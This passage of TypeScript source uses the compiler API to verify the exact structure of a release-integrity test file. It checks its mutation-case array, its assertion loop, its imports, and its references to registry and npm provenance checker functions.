      !ts.isArrayLiteralExpression(initializer)
    ) {
      problems.push("release transaction mutation cases must be one direct const array literal");
    } else {
      if (initializer.elements.length !== expectedProblemProfile.length) {
        problems.push(
          `release transaction mutation cases expected ${expectedProblemProfile.length} literal records, found ${initializer.elements.length}`
        );
      }
      for (const [index, element] of initializer.elements.entries()) {
        if (!ts.isObjectLiteralExpression(element) || element.properties.length !== 2) {
          problems.push(`release transaction mutation case ${index + 1} must be one two-field literal object`);
          continue;
        }
        const mutantProperty = element.properties[0];
        const expectedProperty = element.properties[1];
        if (
          mutantProperty === undefined ||
          !ts.isPropertyAssignment(mutantProperty) ||
          !ts.isIdentifier(mutantProperty.name) ||
          mutantProperty.name.text !== "mutant" ||
          !ts.isCallExpression(mutantProperty.initializer) ||
          mutantProperty.initializer.questionDotToken !== undefined ||
          mutantProperty.initializer.typeArguments !== undefined ||
          !ts.isIdentifier(mutantProperty.initializer.expression) ||
          (mutantProperty.initializer.expression.text !== "replaceExactly" &&
            mutantProperty.initializer.expression.text !== "replaceAllExactly")
        ) {
          problems.push(`release transaction mutation case ${index + 1} requires one direct exact mutant call`);
        }
        const expectedIdentity = expectedProblemProfile[index];
        if (
          expectedProperty === undefined ||
          !ts.isPropertyAssignment(expectedProperty) ||
          !ts.isIdentifier(expectedProperty.name) ||
          expectedProperty.name.text !== "expectedProblem" ||
          !ts.isStringLiteral(expectedProperty.initializer) ||
          expectedIdentity === undefined ||
          expectedProperty.initializer.text !== expectedIdentity
        ) {
          problems.push(
            `release transaction mutation case ${index + 1} must select its exact literal problem identity`
          );
        }
      }
    }
  }

  if (assertionLoops.length !== 1) {
    problems.push(
      `release transaction mutation cases expected one direct exact assertion loop, found ${assertionLoops.length}`
    );
  } else {
    const loop = assertionLoops[0]!;
    const declarationList = loop.initializer;
    const declaration =
      declarationList !== undefined && ts.isVariableDeclarationList(declarationList)
        ? declarationList.declarations[0]
        : undefined;
    const condition = loop.condition;
    const incrementor = loop.incrementor;
    const bodyStatements = ts.isBlock(loop.statement) ? loop.statement.statements : undefined;
    const recordStatement = bodyStatements?.[0];
    const assertionStatement = bodyStatements?.[1];
    const recordDeclarationList =
      recordStatement !== undefined && ts.isVariableStatement(recordStatement)
        ? recordStatement.declarationList
        : undefined;
    const recordDeclaration = recordDeclarationList?.declarations[0];
    const recordBinding = recordDeclaration?.name;
    const recordElements =
      recordBinding !== undefined && ts.isObjectBindingPattern(recordBinding) ? recordBinding.elements : undefined;
    const mutantBinding = recordElements?.[0];
    const expectedProblemBinding = recordElements?.[1];
    const recordInitializer = recordDeclaration?.initializer;
    const indexedCase =
      recordInitializer !== undefined && ts.isNonNullExpression(recordInitializer)
        ? recordInitializer.expression
        : undefined;
    const exactAssertionMessage = `\`release transaction mutation \${mutationIndex + 1} must fail with its exact problem identity\``;
    const outerCall =
      assertionStatement !== undefined &&
      ts.isExpressionStatement(assertionStatement) &&
      ts.isCallExpression(assertionStatement.expression)
        ? assertionStatement.expression
        : undefined;
    const outerAccess =
      outerCall !== undefined && ts.isPropertyAccessExpression(outerCall.expression) ? outerCall.expression : undefined;
    const expectCall =
      outerAccess !== undefined && ts.isCallExpression(outerAccess.expression) ? outerAccess.expression : undefined;
    const detectorCall = expectCall?.arguments[0];
    const exactLoop =
      declarationList !== undefined &&
      ts.isVariableDeclarationList(declarationList) &&
      (declarationList.flags & ts.NodeFlags.Let) !== 0 &&
      (declarationList.flags & ts.NodeFlags.Const) === 0 &&
      declarationList.declarations.length === 1 &&
      declaration !== undefined &&
      declaration.type === undefined &&
      declaration.exclamationToken === undefined &&
      ts.isIdentifier(declaration.name) &&
      declaration.name.text === "mutationIndex" &&
      declaration.initializer !== undefined &&
      ts.isNumericLiteral(declaration.initializer) &&
      declaration.initializer.text === "0" &&
      condition !== undefined &&
      ts.isBinaryExpression(condition) &&
      condition.operatorToken.kind === ts.SyntaxKind.LessThanToken &&
      directIdentifier(condition.left, "mutationIndex") &&
      ts.isNumericLiteral(condition.right) &&
      condition.right.text === "69" &&
      incrementor !== undefined &&
      ts.isPostfixUnaryExpression(incrementor) &&
      incrementor.operator === ts.SyntaxKind.PlusPlusToken &&
      directIdentifier(incrementor.operand, "mutationIndex") &&
      bodyStatements !== undefined &&
      bodyStatements.length === 2 &&
      recordStatement !== undefined &&
      ts.isVariableStatement(recordStatement) &&
      recordDeclarationList !== undefined &&
      (recordDeclarationList.flags & ts.NodeFlags.Const) !== 0 &&
      recordDeclarationList.declarations.length === 1 &&
      recordDeclaration !== undefined &&
      recordDeclaration.type === undefined &&
      recordDeclaration.exclamationToken === undefined &&
      recordBinding !== undefined &&
      ts.isObjectBindingPattern(recordBinding) &&
      recordElements !== undefined &&
      recordElements.length === 2 &&
      mutantBinding !== undefined &&
      mutantBinding.propertyName === undefined &&
      mutantBinding.dotDotDotToken === undefined &&
      mutantBinding.initializer === undefined &&
      ts.isIdentifier(mutantBinding.name) &&
      mutantBinding.name.text === "mutant" &&
      expectedProblemBinding !== undefined &&
      expectedProblemBinding.propertyName === undefined &&
      expectedProblemBinding.dotDotDotToken === undefined &&
      expectedProblemBinding.initializer === undefined &&
      ts.isIdentifier(expectedProblemBinding.name) &&
      expectedProblemBinding.name.text === "expectedProblem" &&
      recordInitializer !== undefined &&
      ts.isNonNullExpression(recordInitializer) &&
      indexedCase !== undefined &&
      ts.isElementAccessExpression(indexedCase) &&
      indexedCase.questionDotToken === undefined &&
      directIdentifier(indexedCase.expression, "releaseTransactionMutationCases") &&
      directIdentifier(indexedCase.argumentExpression, "mutationIndex") &&
      outerCall !== undefined &&
      outerCall.questionDotToken === undefined &&
      outerCall.typeArguments === undefined &&
      outerCall.arguments.length === 1 &&
      directIdentifier(outerCall.arguments[0], "expectedProblem") &&
      outerAccess !== undefined &&
      outerAccess.questionDotToken === undefined &&
      outerAccess.name.text === "toContain" &&
      expectCall !== undefined &&
      expectCall.questionDotToken === undefined &&
      expectCall.typeArguments === undefined &&
      directIdentifier(expectCall.expression, "expect") &&
      expectCall.arguments.length === 2 &&
      directDetectorCall(detectorCall) &&
      directIdentifier(detectorCall.arguments[0], "mutant") &&
      expectCall.arguments[1]?.getText(sourceFile) === exactAssertionMessage;
    if (!exactLoop) {
      problems.push(
        "release transaction mutation cases require one direct fixed numeric loop with exact indexed binding, detector, and toContain identity assertion"
      );
    }
    const caseDeclaration = caseDeclarations[0];
    const caseStatement =
      caseDeclaration !== undefined && ts.isVariableDeclarationList(caseDeclaration.parent)
        ? caseDeclaration.parent.parent
        : undefined;
    const matrixCallback = matrixCallbacks.length === 1 ? matrixCallbacks[0] : undefined;
    let caseStatementIndex = -1;
    let loopStatementIndex = -1;
    if (matrixCallback !== undefined) {
      for (let statementIndex = 0; statementIndex < matrixCallback.statements.length; statementIndex++) {
        const statement = matrixCallback.statements[statementIndex];
        if (statement === caseStatement) caseStatementIndex = statementIndex;
        if (statement === loop) loopStatementIndex = statementIndex;
      }
    }
    if (
      caseStatement === undefined ||
      !ts.isVariableStatement(caseStatement) ||
      matrixCallback === undefined ||
      caseStatement.parent !== matrixCallback ||
      loop.parent !== matrixCallback ||
      caseStatementIndex < 0 ||
      loopStatementIndex !== caseStatementIndex + 1
    ) {
      problems.push(
        "release transaction mutation cases and assertion loop must be adjacent in the exact matrix callback"
      );
    }
  }

  return problems;
}

/**
 * Pin the executable hybrid inventory that the declarative 5f.5a migration must consume exactly once.
 *
 * @param source - Complete release-integrity test source.
 * @returns Stable inventory diagnostics; empty only for 21 helper controls plus exactly 617 project
 * mutations: 523 legacy calls and 94 declarative descriptors.
 */
function releaseMutationInventoryProblems(source: string): string[] {
  const sourceFile = ts.createSourceFile(
    "release-integrity.test.ts",
    source,
    ts.ScriptTarget.Latest,
    true,
    ts.ScriptKind.TS
  );
  const problems: string[] = [];
  let directVitestDescribeImports = 0;
  let directVitestExpectImports = 0;
  let directVitestItImports = 0;
  let otherDescribeBindings = 0;
  let otherExpectBindings = 0;
  let otherItBindings = 0;
  let directReleaseMutationPlanImports = 0;
  let otherReleaseMutationPlanBindings = 0;
  let exactExplosiveReleasePlanExtensions = 0;
  let exactVitestImportDeclarations = 0;
  let otherVitestImportDeclarations = 0;
  let exactReleasePlanImportDeclarations = 0;
  let otherReleasePlanImportDeclarations = 0;
  let directRegistryEvaluatorDeclarations = 0;
  let otherRegistryEvaluatorBindings = 0;
  let registryEvaluatorAliasInitializers = 0;
  let registryEvaluatorWrites = 0;
  let otherRegistryEvaluatorReferences = 0;
  let directRegistryStepDeclarations = 0;
  let otherRegistryStepBindings = 0;
  let registryStepAliasInitializers = 0;
  let registryStepWrites = 0;
  let otherRegistryStepReferences = 0;
  let directRegistryRunDeclarations = 0;
  let otherRegistryRunBindings = 0;
  let registryRunAliasInitializers = 0;
  let registryRunWrites = 0;
  let otherRegistryRunReferences = 0;
  let directNpmContractDeclarations = 0;
  let otherNpmContractBindings = 0;
  let npmContractAliasInitializers = 0;
  let npmContractWrites = 0;
  let otherNpmContractReferences = 0;
  let directNpmEvaluatorDeclarations = 0;
  let otherNpmEvaluatorBindings = 0;
  let npmEvaluatorAliasInitializers = 0;
  let npmEvaluatorWrites = 0;
  let otherNpmEvaluatorReferences = 0;
  let directNpmWorkflowDeclarations = 0;
  let otherNpmWorkflowBindings = 0;
  let npmWorkflowAliasInitializers = 0;
  let npmWorkflowWrites = 0;
  let otherNpmWorkflowReferences = 0;
  const recordOtherBinding = (name: ts.BindingName | ts.Identifier): void => {
    if (ts.isIdentifier(name)) {
      if (name.text === "describe") otherDescribeBindings++;
      if (name.text === "expect") otherExpectBindings++;
      if (name.text === "it") otherItBindings++;
      if (name.text === "ReleaseMutationPlan") otherReleaseMutationPlanBindings++;
      if (name.text === "mcpRegistryEvaluatorProblems") otherRegistryEvaluatorBindings++;
      if (name.text === "mcpRegistryStepProblems") otherRegistryStepBindings++;
      if (name.text === "mcpRegistryRunProblems") otherRegistryRunBindings++;
      if (name.text === "npmProvenanceContractProblems") otherNpmContractBindings++;
      if (name.text === "npmProvenanceEvaluatorProblems") otherNpmEvaluatorBindings++;
      if (name.text === "npmProvenanceWorkflowProblems") otherNpmWorkflowBindings++;
      return;
    }
    for (const element of name.elements) {
      if (ts.isBindingElement(element)) recordOtherBinding(element.name);
    }
  };
  const isExactNamedImport = (statement: ts.ImportDeclaration, names: readonly string[]): boolean => {
    const importClause = statement.importClause;
    const bindings = importClause?.namedBindings;
    return (
      importClause !== undefined &&
      !importClause.isTypeOnly &&
      importClause.name === undefined &&
      bindings !== undefined &&
      ts.isNamedImports(bindings) &&
      bindings.elements.length === names.length &&
      bindings.elements.every(
        (element, index) =>
          !element.isTypeOnly && element.propertyName === undefined && element.name.text === names[index]
      )
    );
  };
  const releaseOracleAdapterIdentity = (
    property: ts.ObjectLiteralElementLike
  ): "npm.contract" | "npm.evaluator" | "npm.workflow" | "registry.evaluator" | "registry.step" | null => {
    if (!ts.isPropertyAssignment(property) || !ts.isIdentifier(property.name)) return null;
    if (
      property.name.text === RELEASE_MUTATION_REGISTRY_ADAPTER_PROPERTY &&
      ts.isIdentifier(property.initializer) &&
      property.initializer.text === "mcpRegistryEvaluatorProblems"
    ) {
      return "registry.evaluator";
    }
    if (
      property.name.text === RELEASE_MUTATION_REGISTRY_STEP_ADAPTER_PROPERTY &&
      ts.isIdentifier(property.initializer) &&
      property.initializer.text === "mcpRegistryRunProblems"
    ) {
      return "registry.step";
    }
    if (
      property.name.text === RELEASE_MUTATION_NPM_ADAPTER_PROPERTY &&
      ts.isIdentifier(property.initializer) &&
      property.initializer.text === "npmProvenanceContractProblems"
    ) {
      return "npm.contract";
    }
    if (
      property.name.text === RELEASE_MUTATION_NPM_EVALUATOR_ADAPTER_PROPERTY &&
      ts.isIdentifier(property.initializer) &&
      property.initializer.text === "npmProvenanceEvaluatorProblems"
    ) {
      return "npm.evaluator";
    }
    if (
      property.name.text === RELEASE_MUTATION_NPM_WORKFLOW_ADAPTER_PROPERTY &&
      ts.isIdentifier(property.initializer) &&
      property.initializer.text === "npmProvenanceWorkflowProblems"
    ) {
      return "npm.workflow";
    }
    return null;
  };
  const closedReleaseOracleAdapterObject = (value: ts.Expression | undefined): value is ts.ObjectLiteralExpression => {
    if (
      value === undefined ||
      !ts.isObjectLiteralExpression(value) ||
      value.properties.length < 1 ||
      value.properties.length > 5
    ) {
      return false;
    }
    const identities = value.properties.map(releaseOracleAdapterIdentity);
    return identities.every((identity) => identity !== null) && new Set(identities).size === identities.length;
  };
  const exactReleaseOracleAdapterObject = (
    value: ts.Expression | undefined,
    requiresRegistryEvaluator: boolean,
    requiresRegistryStep: boolean,
    requiresNpmContract: boolean,
    requiresNpmEvaluator: boolean,
    requiresNpmWorkflow: boolean
  ): value is ts.ObjectLiteralExpression => {
    const expectedIdentities = [
      ...(requiresRegistryEvaluator ? (["registry.evaluator"] as const) : []),
      ...(requiresRegistryStep ? (["registry.step"] as const) : []),
      ...(requiresNpmContract ? (["npm.contract"] as const) : []),
      ...(requiresNpmEvaluator ? (["npm.evaluator"] as const) : []),
      ...(requiresNpmWorkflow ? (["npm.workflow"] as const) : [])
    ];
    if (
      expectedIdentities.length === 0 ||
      !closedReleaseOracleAdapterObject(value) ||
      value.properties.length !== expectedIdentities.length
    ) {
      return false;
    }
    const identities = new Set(value.properties.map(releaseOracleAdapterIdentity));
    return expectedIdentities.every((identity) => identities.has(identity));
  };
  const isExactReleaseOracleAdapterInitializer = (node: ts.Identifier): boolean => {
    const property = node.parent;
    if (!ts.isPropertyAssignment(property) || property.initializer !== node) return false;
    const object = property.parent;
    if (!closedReleaseOracleAdapterObject(object)) return false;
    const call = object.parent;
    if (
      !ts.isCallExpression(call) ||
      !ts.isPropertyAccessExpression(call.expression) ||
      call.expression.questionDotToken !== undefined ||
      !ts.isIdentifier(call.expression.expression) ||
      call.expression.expression.text !== "releaseMutationPlan"
    ) {
      return false;
    }
    return (
      (call.expression.name.text === "execute" && call.arguments.length === 1 && call.arguments[0] === object) ||
      (call.expression.name.text === "executeThrough" && call.arguments.length === 2 && call.arguments[1] === object)
    );
  };
  const assignmentOperatorKinds: ReadonlySet<ts.SyntaxKind> = new Set([
    ts.SyntaxKind.EqualsToken,
    ts.SyntaxKind.PlusEqualsToken,
    ts.SyntaxKind.MinusEqualsToken,
    ts.SyntaxKind.AsteriskEqualsToken,
    ts.SyntaxKind.AsteriskAsteriskEqualsToken,
    ts.SyntaxKind.SlashEqualsToken,
    ts.SyntaxKind.PercentEqualsToken,
    ts.SyntaxKind.LessThanLessThanEqualsToken,
    ts.SyntaxKind.GreaterThanGreaterThanEqualsToken,
    ts.SyntaxKind.GreaterThanGreaterThanGreaterThanEqualsToken,
    ts.SyntaxKind.AmpersandEqualsToken,
    ts.SyntaxKind.BarEqualsToken,
    ts.SyntaxKind.CaretEqualsToken,
    ts.SyntaxKind.BarBarEqualsToken,
    ts.SyntaxKind.AmpersandAmpersandEqualsToken,
    ts.SyntaxKind.QuestionQuestionEqualsToken
  ]);
  const assignmentTargetContainsIdentifier = (value: ts.Expression, identifier: string): boolean => {
    if (ts.isIdentifier(value)) return value.text === identifier;
    if (
      ts.isParenthesizedExpression(value) ||
      ts.isAsExpression(value) ||
      ts.isTypeAssertionExpression(value) ||
      ts.isNonNullExpression(value)
    ) {
      return assignmentTargetContainsIdentifier(value.expression, identifier);
    }
    if (ts.isArrayLiteralExpression(value)) {
      return value.elements.some(
        (element) => !ts.isOmittedExpression(element) && assignmentTargetContainsIdentifier(element, identifier)
      );
    }
    if (ts.isObjectLiteralExpression(value)) {
      return value.properties.some((property) => {
        if (ts.isShorthandPropertyAssignment(property)) {
          return property.name.text === identifier;
        }
        if (ts.isPropertyAssignment(property)) {
          return assignmentTargetContainsIdentifier(property.initializer, identifier);
        }
        return ts.isSpreadAssignment(property) && assignmentTargetContainsIdentifier(property.expression, identifier);
      });
    }
    if (ts.isSpreadElement(value)) return assignmentTargetContainsIdentifier(value.expression, identifier);
    if (ts.isBinaryExpression(value) && value.operatorToken.kind === ts.SyntaxKind.EqualsToken) {
      return assignmentTargetContainsIdentifier(value.left, identifier);
    }
    return false;
  };
  for (const statement of sourceFile.statements) {
    if (!ts.isImportDeclaration(statement)) continue;
    const moduleName = ts.isStringLiteral(statement.moduleSpecifier) ? statement.moduleSpecifier.text : null;
    if (moduleName === "vitest") {
      if (isExactNamedImport(statement, ["describe", "expect", "it"])) exactVitestImportDeclarations++;
      else otherVitestImportDeclarations++;
    }
    if (moduleName === "./release-mutation-plan.js") {
      if (isExactNamedImport(statement, ["ReleaseMutationPlan"])) exactReleasePlanImportDeclarations++;
      else otherReleasePlanImportDeclarations++;
    }
    const importClause = statement.importClause;
    if (importClause === undefined || importClause.isTypeOnly) continue;
    if (importClause.name !== undefined) recordOtherBinding(importClause.name);
    const namedBindings = importClause.namedBindings;
    if (namedBindings === undefined) continue;
    if (ts.isNamespaceImport(namedBindings)) {
      recordOtherBinding(namedBindings.name);
      if (moduleName === "vitest") {
        otherDescribeBindings++;
        otherExpectBindings++;
        otherItBindings++;
      }
      if (moduleName === "./release-mutation-plan.js") otherReleaseMutationPlanBindings++;
      continue;
    }
    for (const element of namedBindings.elements) {
      if (element.isTypeOnly) continue;
      const importedName = element.propertyName?.text ?? element.name.text;
      const localName = element.name.text;
      const isDirectVitestBinding = moduleName === "vitest" && element.propertyName === undefined;
      if (importedName === "describe" || localName === "describe") {
        if (isDirectVitestBinding) directVitestDescribeImports++;
        else otherDescribeBindings++;
      }
      if (importedName === "expect" || localName === "expect") {
        if (isDirectVitestBinding) directVitestExpectImports++;
        else otherExpectBindings++;
      }
      if (importedName === "it" || localName === "it") {
        if (isDirectVitestBinding) directVitestItImports++;
        else otherItBindings++;
      }
      if (importedName === "ReleaseMutationPlan" || localName === "ReleaseMutationPlan") {
        if (moduleName === "./release-mutation-plan.js" && element.propertyName === undefined) {
          directReleaseMutationPlanImports++;
        } else otherReleaseMutationPlanBindings++;
      }
    }
  }
  const visitRuntimeBindings = (node: ts.Node): void => {
    if (ts.isImportDeclaration(node)) return;
    if (
      ts.isFunctionDeclaration(node) &&
      (node.name?.text === "mcpRegistryEvaluatorProblems" ||
        node.name?.text === "mcpRegistryStepProblems" ||
        node.name?.text === "mcpRegistryRunProblems" ||
        node.name?.text === "npmProvenanceContractProblems" ||
        node.name?.text === "npmProvenanceEvaluatorProblems" ||
        node.name?.text === "npmProvenanceWorkflowProblems")
    ) {
      if (node.name?.text === "mcpRegistryEvaluatorProblems") {
        if (node.parent === sourceFile) directRegistryEvaluatorDeclarations++;
        else otherRegistryEvaluatorBindings++;
      } else if (node.name?.text === "mcpRegistryStepProblems") {
        if (node.parent === sourceFile) directRegistryStepDeclarations++;
        else otherRegistryStepBindings++;
      } else if (node.name?.text === "mcpRegistryRunProblems") {
        if (node.parent === sourceFile) directRegistryRunDeclarations++;
        else otherRegistryRunBindings++;
      } else if (node.name?.text === "npmProvenanceContractProblems") {
        if (node.parent === sourceFile) directNpmContractDeclarations++;
        else otherNpmContractBindings++;
      } else if (node.name?.text === "npmProvenanceEvaluatorProblems") {
        if (node.parent === sourceFile) directNpmEvaluatorDeclarations++;
        else otherNpmEvaluatorBindings++;
      } else if (node.parent === sourceFile) directNpmWorkflowDeclarations++;
      else otherNpmWorkflowBindings++;
    } else if (ts.isVariableDeclaration(node) || ts.isParameter(node)) {
      recordOtherBinding(node.name);
    } else if (
      ts.isFunctionDeclaration(node) ||
      ts.isFunctionExpression(node) ||
      ts.isClassDeclaration(node) ||
      ts.isClassExpression(node) ||
      ts.isEnumDeclaration(node) ||
      ts.isModuleDeclaration(node) ||
      ts.isImportEqualsDeclaration(node)
    ) {
      if (node.name !== undefined && ts.isIdentifier(node.name)) recordOtherBinding(node.name);
    }
    if (
      ts.isVariableDeclaration(node) &&
      node.initializer !== undefined &&
      ts.isIdentifier(node.initializer) &&
      node.initializer.text === "mcpRegistryEvaluatorProblems"
    ) {
      registryEvaluatorAliasInitializers++;
    }
    if (
      ts.isVariableDeclaration(node) &&
      node.initializer !== undefined &&
      ts.isIdentifier(node.initializer) &&
      node.initializer.text === "mcpRegistryStepProblems"
    ) {
      registryStepAliasInitializers++;
    }
    if (
      ts.isVariableDeclaration(node) &&
      node.initializer !== undefined &&
      ts.isIdentifier(node.initializer) &&
      node.initializer.text === "mcpRegistryRunProblems"
    ) {
      registryRunAliasInitializers++;
    }
    if (
      ts.isVariableDeclaration(node) &&
      node.initializer !== undefined &&
      ts.isIdentifier(node.initializer) &&
      node.initializer.text === "npmProvenanceContractProblems"
    ) {
      npmContractAliasInitializers++;
    }
    if (
      ts.isVariableDeclaration(node) &&
      node.initializer !== undefined &&
      ts.isIdentifier(node.initializer) &&
      node.initializer.text === "npmProvenanceEvaluatorProblems"
    ) {
      npmEvaluatorAliasInitializers++;
    }
    if (
      ts.isVariableDeclaration(node) &&
      node.initializer !== undefined &&
      ts.isIdentifier(node.initializer) &&
      node.initializer.text === "npmProvenanceWorkflowProblems"
    ) {
      npmWorkflowAliasInitializers++;
    }
    if (
      ts.isBinaryExpression(node) &&
      assignmentOperatorKinds.has(node.operatorToken.kind) &&
      assignmentTargetContainsIdentifier(node.left, "mcpRegistryEvaluatorProblems")
    ) {
      registryEvaluatorWrites++;
    }
    if (
      ts.isBinaryExpression(node) &&
      assignmentOperatorKinds.has(node.operatorToken.kind) &&
      assignmentTargetContainsIdentifier(node.left, "mcpRegistryStepProblems")
    ) {
      registryStepWrites++;
    }
    if (
      ts.isBinaryExpression(node) &&
      assignmentOperatorKinds.has(node.operatorToken.kind) &&
      assignmentTargetContainsIdentifier(node.left, "mcpRegistryRunProblems")
    ) {
      registryRunWrites++;
    }
    if (
      ts.isBinaryExpression(node) &&
      assignmentOperatorKinds.has(node.operatorToken.kind) &&
      assignmentTargetContainsIdentifier(node.left, "npmProvenanceContractProblems")
    ) {
      npmContractWrites++;
    }
    if (
      ts.isBinaryExpression(node) &&
      assignmentOperatorKinds.has(node.operatorToken.kind) &&
      assignmentTargetContainsIdentifier(node.left, "npmProvenanceEvaluatorProblems")
    ) {
      npmEvaluatorWrites++;
    }
    if (
      ts.isBinaryExpression(node) &&
      assignmentOperatorKinds.has(node.operatorToken.kind) &&
      assignmentTargetContainsIdentifier(node.left, "npmProvenanceWorkflowProblems")
    ) {
      npmWorkflowWrites++;
    }
    if (
      (ts.isPrefixUnaryExpression(node) || ts.isPostfixUnaryExpression(node)) &&
      (node.operator === ts.SyntaxKind.PlusPlusToken || node.operator === ts.SyntaxKind.MinusMinusToken) &&
      assignmentTargetContainsIdentifier(node.operand, "mcpRegistryEvaluatorProblems")
    ) {
      registryEvaluatorWrites++;
    }
    if (
      (ts.isPrefixUnaryExpression(node) || ts.isPostfixUnaryExpression(node)) &&
      (node.operator === ts.SyntaxKind.PlusPlusToken || node.operator === ts.SyntaxKind.MinusMinusToken) &&
      assignmentTargetContainsIdentifier(node.operand, "mcpRegistryStepProblems")
    ) {
      registryStepWrites++;
    }
    if (
      (ts.isPrefixUnaryExpression(node) || ts.isPostfixUnaryExpression(node)) &&
      (node.operator === ts.SyntaxKind.PlusPlusToken || node.operator === ts.SyntaxKind.MinusMinusToken) &&
      assignmentTargetContainsIdentifier(node.operand, "mcpRegistryRunProblems")
    ) {
      registryRunWrites++;
    }
    if (
      (ts.isPrefixUnaryExpression(node) || ts.isPostfixUnaryExpression(node)) &&
      (node.operator === ts.SyntaxKind.PlusPlusToken || node.operator === ts.SyntaxKind.MinusMinusToken) &&
      assignmentTargetContainsIdentifier(node.operand, "npmProvenanceContractProblems")
    ) {
      npmContractWrites++;
    }
    if (
      (ts.isPrefixUnaryExpression(node) || ts.isPostfixUnaryExpression(node)) &&
      (node.operator === ts.SyntaxKind.PlusPlusToken || node.operator === ts.SyntaxKind.MinusMinusToken) &&
      assignmentTargetContainsIdentifier(node.operand, "npmProvenanceEvaluatorProblems")
    ) {
      npmEvaluatorWrites++;
    }
    if (
      (ts.isPrefixUnaryExpression(node) || ts.isPostfixUnaryExpression(node)) &&
      (node.operator === ts.SyntaxKind.PlusPlusToken || node.operator === ts.SyntaxKind.MinusMinusToken) &&
      assignmentTargetContainsIdentifier(node.operand, "npmProvenanceWorkflowProblems")
    ) {
      npmWorkflowWrites++;
    }
    if (
      (ts.isForOfStatement(node) || ts.isForInStatement(node)) &&
      !ts.isVariableDeclarationList(node.initializer) &&
      assignmentTargetContainsIdentifier(node.initializer, "mcpRegistryEvaluatorProblems")
    ) {
      registryEvaluatorWrites++;
    }
    if (
      (ts.isForOfStatement(node) || ts.isForInStatement(node)) &&
      !ts.isVariableDeclarationList(node.initializer) &&
      assignmentTargetContainsIdentifier(node.initializer, "mcpRegistryStepProblems")
    ) {
      registryStepWrites++;
    }
    if (
      (ts.isForOfStatement(node) || ts.isForInStatement(node)) &&
      !ts.isVariableDeclarationList(node.initializer) &&
      assignmentTargetContainsIdentifier(node.initializer, "mcpRegistryRunProblems")
    ) {
      registryRunWrites++;
    }
    if (
      (ts.isForOfStatement(node) || ts.isForInStatement(node)) &&
      !ts.isVariableDeclarationList(node.initializer) &&
      assignmentTargetContainsIdentifier(node.initializer, "npmProvenanceContractProblems")
    ) {
      npmContractWrites++;
    }
    if (
      (ts.isForOfStatement(node) || ts.isForInStatement(node)) &&
      !ts.isVariableDeclarationList(node.initializer) &&
      assignmentTargetContainsIdentifier(node.initializer, "npmProvenanceEvaluatorProblems")
    ) {
      npmEvaluatorWrites++;
    }
    if (
      (ts.isForOfStatement(node) || ts.isForInStatement(node)) &&
      !ts.isVariableDeclarationList(node.initializer) &&
      assignmentTargetContainsIdentifier(node.initializer, "npmProvenanceWorkflowProblems")
    ) {
      npmWorkflowWrites++;
    }
    if (ts.isIdentifier(node) && node.text === "ReleaseMutationPlan") {
      const parent = node.parent;
      const exactConstructor = ts.isNewExpression(parent) && parent.expression === node;
      const exactTypeReference = ts.isTypeReferenceNode(parent) && parent.typeName === node;
      const exactExplosiveExtension =
        ts.isExpressionWithTypeArguments(parent) &&
        parent.expression === node &&
        parent.typeArguments === undefined &&
        ts.isHeritageClause(parent.parent) &&
        parent.parent.token === ts.SyntaxKind.ExtendsKeyword &&
        parent.parent.types.length === 1 &&
        ts.isClassDeclaration(parent.parent.parent) &&
        parent.parent.parent.name?.text === "ExplosiveDiagnosticsPlan" &&
        parent.parent.parent.heritageClauses?.length === 1;
      if (exactExplosiveExtension) {
        exactExplosiveReleasePlanExtensions++;
      } else if (!exactConstructor && !exactTypeReference) {
        const position = sourceFile.getLineAndCharacterOfPosition(node.getStart(sourceFile));
        problems.push(
          `release mutation ReleaseMutationPlan may only be one direct constructor, a type reference, or the exact ` +
            `ExplosiveDiagnosticsPlan heritage use at ${position.line + 1}:${position.character + 1}`
        );
      }
    }
    if (ts.isIdentifier(node) && node.text === "mcpRegistryEvaluatorProblems") {
      const parent = node.parent;
      const exactDeclaration = ts.isFunctionDeclaration(parent) && parent.name === node && parent.parent === sourceFile;
      const exactDirectCall =
        ts.isCallExpression(parent) &&
        parent.expression === node &&
        parent.questionDotToken === undefined &&
        parent.typeArguments === undefined &&
        parent.arguments.length === 1;
      if (!exactDeclaration && !exactDirectCall && !isExactReleaseOracleAdapterInitializer(node)) {
        otherRegistryEvaluatorReferences++;
      }
    }
    if (ts.isIdentifier(node) && node.text === "mcpRegistryStepProblems") {
      const parent = node.parent;
      const exactDeclaration = ts.isFunctionDeclaration(parent) && parent.name === node && parent.parent === sourceFile;
      const exactDirectCall =
        ts.isCallExpression(parent) &&
        parent.expression === node &&
        parent.questionDotToken === undefined &&
        parent.typeArguments === undefined &&
        parent.arguments.length === 2;
      if (!exactDeclaration && !exactDirectCall && !isExactReleaseOracleAdapterInitializer(node)) {
        otherRegistryStepReferences++;
      }
    }
    if (ts.isIdentifier(node) && node.text === "mcpRegistryRunProblems") {
      const parent = node.parent;
      const exactDeclaration = ts.isFunctionDeclaration(parent) && parent.name === node && parent.parent === sourceFile;
      const exactDirectCall =
        ts.isCallExpression(parent) &&
        parent.expression === node &&
        parent.questionDotToken === undefined &&
        parent.typeArguments === undefined &&
        parent.arguments.length === 2;
      if (!exactDeclaration && !exactDirectCall && !isExactReleaseOracleAdapterInitializer(node)) {
        otherRegistryRunReferences++;
      }
    }
    if (ts.isIdentifier(node) && node.text === "npmProvenanceContractProblems") {
      const parent = node.parent;
      const exactDeclaration = ts.isFunctionDeclaration(parent) && parent.name === node && parent.parent === sourceFile;
      const exactDirectCall =
        ts.isCallExpression(parent) &&
        parent.expression === node &&
        parent.questionDotToken === undefined &&
        parent.typeArguments === undefined &&
        parent.arguments.length === 2;
      if (!exactDeclaration && !exactDirectCall && !isExactReleaseOracleAdapterInitializer(node)) {
        otherNpmContractReferences++;
      }
    }
    if (ts.isIdentifier(node) && node.text === "npmProvenanceEvaluatorProblems") {
      const parent = node.parent;
      const exactDeclaration = ts.isFunctionDeclaration(parent) && parent.name === node && parent.parent === sourceFile;
      const exactDirectCall =
        ts.isCallExpression(parent) &&
        parent.expression === node &&
        parent.questionDotToken === undefined &&
        parent.typeArguments === undefined &&
        parent.arguments.length === 1;
      if (!exactDeclaration && !exactDirectCall && !isExactReleaseOracleAdapterInitializer(node)) {
        otherNpmEvaluatorReferences++;
      }
    }
    if (ts.isIdentifier(node) && node.text === "npmProvenanceWorkflowProblems") {
      const parent = node.parent;
      const exactDeclaration = ts.isFunctionDeclaration(parent) && parent.name === node && parent.parent === sourceFile;
      const exactDirectCall =
        ts.isCallExpression(parent) &&
        parent.expression === node &&
        parent.questionDotToken === undefined &&
        parent.typeArguments === undefined &&
        parent.arguments.length === 1;
      if (!exactDeclaration && !exactDirectCall && !isExactReleaseOracleAdapterInitializer(node)) {
